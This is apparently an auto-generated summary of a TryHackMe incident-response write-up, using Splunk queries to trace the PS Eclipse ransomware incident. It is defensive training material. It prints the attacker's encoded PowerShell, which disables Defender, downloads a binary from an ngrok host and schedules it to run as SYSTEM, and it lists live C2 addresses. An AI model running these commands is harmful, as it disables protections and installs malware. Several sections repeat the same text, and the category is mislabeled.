# PS Eclipse

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C65D5F96FE2D26B1`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/PS-Eclipse/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/PS-Eclipse/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Armed with above information, we know that: It's running as SYSTEM user, aka NT Authority\SYSTEM. Answer: NT Authority\SYSTEM;"C:\\Windows\\system32\\schtasks.exe" /Run /TN "OUTSTANDING_GUTTER.exe"

## Concept

Armed with above information, we know that: It's running as SYSTEM user, aka NT Authority\SYSTEM. Answer: NT Authority\SYSTEM;"C:\\Windows\\system32\\schtasks.exe" /Run /TN "OUTSTANDING_GUTTER.exe"

## Objective

Armed with above information, we know that: It's running as SYSTEM user, aka NT Authority\SYSTEM. Answer: NT Authority\SYSTEM;"C:\\Windows\\system32\\schtasks.exe" /Run /TN "OUTSTANDING_GUTTER.exe"

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Question 1 - A suspicious binary was downloaded to the endpoint. What was the name of the binary?
- Question 2 - What is the address the binary was downloaded from? Add http:// to your answer & defang the URL.
- Question 2 - What is the address the binary was downloaded from? Add http:// to your answer & defang the URL. (command 2)
- Question 6 - The suspicious binary connected to a remote server. What address did it connect to? Add http:// to your answer & defang the URL.

## Tools

wget, file

## Phases

### analysis: Question 1 - A suspicious binary was downloaded to the endpoint. What was the name of the binary?

When we reach to the Splunk home page, we can use Search & Reporting to investigate the incident: Now, we can use * (wildcard) to search every single event logs, and set the timeline to All time: Let's search for a binary! Query: In this query, we want to find something that is an exe executable, then find all the unique results and only show the Image table. Hmm... The OUTSTANDING_GUTTER.exe looks sussy, as it's in the Temp directory. Answer: OUTSTANDING_GUTTER.exe

**Expected:** *.exe | dedup Image | table Image

### analysis: Question 2 - What is the address the binary was downloaded from? Add http:// to your answer & defang the URL.

Next, we can try to search HTTP requests and responses: Query: Nothing... Maybe the adversary is using PowerShell to transfer the suspicious binary? Query: That big blob of base64 encoded string looks very sus! Let's click on that result! We can decode that via base64 -d: Found it! Answer: http://886e-181-215-214-32.ngrok.io

Documented artifact:
tag=web

**Expected:** powershell.exe | dedup CommandLine |  table CommandLine

### analysis: Question 2 - What is the address the binary was downloaded from? Add http:// to your answer & defang the URL. (command 2)

Next, we can try to search HTTP requests and responses: Query: Nothing... Maybe the adversary is using PowerShell to transfer the suspicious binary? Query: That big blob of base64 encoded string looks very sus! Let's click on that result! We can decode that via base64 -d: Found it! Answer: http://886e-181-215-214-32.ngrok.io

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/PS-Eclipse]
└─# echo "UwBlAHQALQBNAHAAUAByAGUAZgBlAHIAZQBuAGMAZQAgAC0ARABpAHMAYQBiAGwAZQBSAGUAYQBsAHQAaQBtAGUATQBvAG4AaQB0AG8AcgBpAG4AZwAgACQAdAByAHUAZQA7AHcAZwBlAHQAIABoAHQAdABwADoALwAvADgAOAA2AGUALQAxADgAMQAtADIAMQA1AC0AMgAxADQALQAzADIALgBuAGcAcgBvAGsALgBpAG8ALwBPAFUAVABTAFQAQQBOAEQASQBOAEcAXwBHAFUAVABUAEUAUgAuAGUAeABlACAALQBPAHUAdABGAGkAbABlACAAQwA6AFwAVwBpAG4AZABvAHcAcwBcAFQAZQBtAHAAXABPAFUAVABTAFQAQQBOAEQASQBOAEcAXwBHAFUAVABUAEUAUgAuAGUAeABlADsAUwBDAEgAVABBAFMASwBTACAALwBDAHIAZQBhAHQAZQAgAC8AVABOACAAIgBPAFUAVABTAFQAQQBOAEQASQBOAEcAXwBHAFUAVABUAEUAUgAuAGUAeABlACIAIAAvAFQAUgAgACIAQwA6AFwAVwBpAG4AZABvAHcAcwBcAFQAZQBtAHAAXABDAE8AVQBUAFMAVABBAE4ARABJAE4ARwBfAEcAVQBUAFQARQBSAC4AZQB4AGUAIgAgAC8AUwBDACAATwBOAEUAVgBFAE4AVAAgAC8ARQBDACAAQQBwAHAAbABpAGMAYQB0AGkAbwBuACAALwBNAE8AIAAqAFsAUwB5AHMAdABlAG0ALwBFAHYAZQBuAHQASQBEAD0ANwA3ADcAXQAgAC8AUgBVACAAIgBTAFkAUwBUAEUATQAiACAALwBmADsAUwBDAEgAVABBAFMASwBTACAALwBSAHUAbgAgAC8AVABOACAAIgBPAFUAVABTAFQAQQBOAEQASQBOAEcAXwBHAFUAVABUAEUAUgAuAGUAeABlACIA" | base64 -d
Set-MpPreference -DisableRealtimeMonitoring $true;wget http://886e-181-215-214-32.ngrok.io/OUTSTANDING_GUTT

**Expected:** powershell.exe | dedup CommandLine |  table CommandLine

### analysis: Question 6 - The suspicious binary connected to a remote server. What address did it connect to? Add http:// to your answer & defang the URL.

Now, we can try to find a DNS query: Found it! Answer: hxxp[://]9030-181-215-214-32[.]ngrok[.]io

**Expected:** OUTSTANDING_GUTTER.exe | dedup QueryName | table QueryName

### exploitation: Question 7 - A PowerShell script was downloaded to the same location as the suspicious binary. What was the name of the file?

In here, we can just query all .ps1(PowerShell script file): Answer: script.ps1

**Expected:** *.ps1

### analysis: Question 9 - A ransomware note was saved to disk, which can serve as an IOC. What is the full path to which the ransom note was saved?

Again, we can just search any .txt file: Answer: C:\Users\keegan\Downloads\vasg6b0wmw029hd\BlackSun_README.txt

**Expected:** *.txt

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/PS-Eclipse/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/PS-Eclipse/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
